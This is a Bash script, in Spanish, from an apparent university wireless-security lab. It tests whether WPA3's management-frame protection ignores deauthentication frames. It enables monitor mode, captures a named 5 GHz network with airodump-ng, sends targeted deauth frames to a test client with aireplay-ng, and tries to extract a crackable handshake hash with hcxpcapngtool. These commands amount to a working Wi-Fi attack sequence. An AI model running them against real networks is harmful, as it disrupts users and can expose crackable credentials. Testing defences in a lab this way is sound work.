#!/usr/bin/env bash
# Paso 7: demostrar que PMF (WPA3) descarta la deauth
set +e
BASE="/home/emilio/Escritorio/Redes Inalambricas/MP7/MP7a"
cd "$BASE" || exit 1
IF=wlan0
BSSID=10:5A:95:4F:90:0B      # Grupo3 5GHz (SAE)
CLIENT=66:6D:A1:60:69:15     # cliente de prueba
sudo iw dev "$IF" set type monitor 2>/dev/null
sudo iw dev "$IF" set power_save off 2>/dev/null
sudo iw dev "$IF" set channel 149 2>/dev/null

rm -f capturas/wpa3_deauth-*.cap capturas/wpa3_deauth-*.csv 2>/dev/null
sudo airodump-ng "$IF" -c 149 --bssid "$BSSID" -w capturas/wpa3_deauth --output-format pcap,csv >/dev/null 2>&1 &
AD=$!
sleep 6

# Actividad del cliente ANTES de la deauth
A=$(tshark -r capturas/wpa3_deauth-01.cap -Y "wlan.ta==$CLIENT || wlan.ra==$CLIENT" 2>/dev/null | wc -l)
echo "Frames del cliente ANTES de deauth: $A"

# Enviar deauth dirigido
echo ">>> Enviando deauth dirigido al cliente (debe ser ignorado por PMF)..."
sudo aireplay-ng --deauth 10 -a "$BSSID" -c "$CLIENT" "$IF" >/dev/null 2>&1
sleep 8

# Actividad DESPUÉS
B=$(tshark -r capturas/wpa3_deauth-01.cap -Y "wlan.ta==$CLIENT || wlan.ra==$CLIENT" 2>/dev/null | wc -l)
EAPOL=$(tshark -r capturas/wpa3_deauth-01.cap -Y "eapol" 2>/dev/null | wc -l)
echo "Frames del cliente DESPUES de deauth: $B  (delta=$((B-A)))"
echo "EAPOL (4-way reconexion) capturados: $EAPOL"

sudo kill -INT $AD 2>/dev/null; sleep 1; sudo pkill -9 airodump-ng 2>/dev/null

echo "=== Veredicto ==="
if [ "$B" -gt "$A" ]; then
  echo "El cliente SIGUE transmitiendo tras la deauth => PMF la DESCARTO (deauth inefectiva)."
else
  echo "El cliente dejo de transmitir (revisar: pudo cambiar de banda/MAC)."
fi
echo "=== ¿Hash crackeable? ==="
hcxpcapngtool -o capturas/wpa3_try.22000 capturas/wpa3_deauth-01.cap 2>&1 | grep -iE 'PMKID|EAPOL|written|does not|RSN' | head
[ -s capturas/wpa3_try.22000 ] && echo "ATENCION: se genero hash" || echo "No se genero hash WPA*02 (SAE no es crackeable como PSK)."
